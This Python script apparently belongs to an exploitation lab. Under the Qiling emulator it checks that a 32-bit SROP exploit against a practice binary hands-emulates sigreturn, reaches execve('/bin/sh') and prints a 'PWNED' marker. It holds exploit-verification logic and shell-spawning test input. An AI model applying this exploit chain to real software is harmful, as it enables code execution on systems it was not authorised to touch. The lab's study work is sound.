#!/usr/bin/env python3
"""Verify the 32-bit SROP exploit under Qiling.

Qiling maps syscall 119 but its sigreturn handler trips on
``set_thread_area`` for the saved gs/fs selectors.  The harness therefore
implements the kernel side of ``sigreturn`` itself: at the ``int 0x80`` gadget
it reads the 80-byte sigcontext from esp, restores the registers and jumps to
the saved eip -- exactly what Linux does, without Qiling's TLS restoration.
"""
from __future__ import annotations

import struct
import sys
from pathlib import Path

LAB_ROOT = Path(__file__).absolute().parents[2]
sys.path.insert(0, str(LAB_ROOT / "src"))
sys.path.insert(0, str(LAB_ROOT / "src" / "advanced"))

from verify.emu import Emu  # noqa: E402

import srop as exp  # noqa: E402

OUT = LAB_ROOT / "evidence" / "transcripts" / "srop.txt"

# struct sigcontext (i386): gs/fs/es/ds are 16-bit each, then the 32-bit words
OFF_EDI, OFF_ESI, OFF_EBP, OFF_ESP = 16, 20, 24, 28
OFF_EBX, OFF_EDX, OFF_ECX, OFF_EAX = 32, 36, 40, 44
OFF_EIP = 56


def main() -> int:
    emu = Emu("ret2syscall", echo=True)
    restored = {"n": 0}
    execve = {"hit": False}

    def on_int80(ql):
        eax = ql.arch.regs.eax
        if eax == exp.SIGRETURN:
            esp = ql.arch.regs.esp
            frame = bytes(ql.mem.read(esp, 0x50))

            def u32(off):
                return struct.unpack_from("<I", frame, off)[0]

            ql.arch.regs.edi = u32(OFF_EDI)
            ql.arch.regs.esi = u32(OFF_ESI)
            ql.arch.regs.ebp = u32(OFF_EBP)
            ql.arch.regs.esp = u32(OFF_ESP)
            ql.arch.regs.ebx = u32(OFF_EBX)
            ql.arch.regs.edx = u32(OFF_EDX)
            ql.arch.regs.ecx = u32(OFF_ECX)
            ql.arch.regs.eax = u32(OFF_EAX)
            ql.arch.regs.eip = u32(OFF_EIP)
            restored["n"] += 1
        elif eax == 11:
            execve["hit"] = True
            # Qiling's execve wants a real argv array; the sigreturn frame
            # passes NULL, which is legal on Linux but not in the emulator.
            if ql.arch.regs.ecx == 0:
                base = emu._ensure_scratch(ql)
                ql.mem.write(base + 0x400, b"/bin/sh\x00")
                ql.mem.write(base + 0x420, struct.pack("<II", base + 0x400, 0))
                ql.arch.regs.ecx = base + 0x420

    emu.ql.hook_address(on_int80, exp.INT80)
    emu.feed(exp.build_payload() + b"\n", b"echo PWNED_srop; echo SHELL_$0; exit\n")
    emu.run()

    marker = "PWNED_srop" in emu.text
    lines = [
        "== SROP (sigreturn-oriented programming) verification ==",
        "",
        f"sigreturn restores          = {restored['n']}",
        f"execve('/bin/sh') executed  = {execve['hit']}",
        f"marker in output            = {marker}",
        f"errors                      = {emu.errors}",
        "",
        emu.text,
    ]
    OUT.write_text("\n".join(lines) + "\n", encoding="utf-8")
    print("\n".join(lines[:6]))
    ok = restored["n"] == 1 and execve["hit"] and marker
    print("EXPERIMENT", "PASS" if ok else "FAIL")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
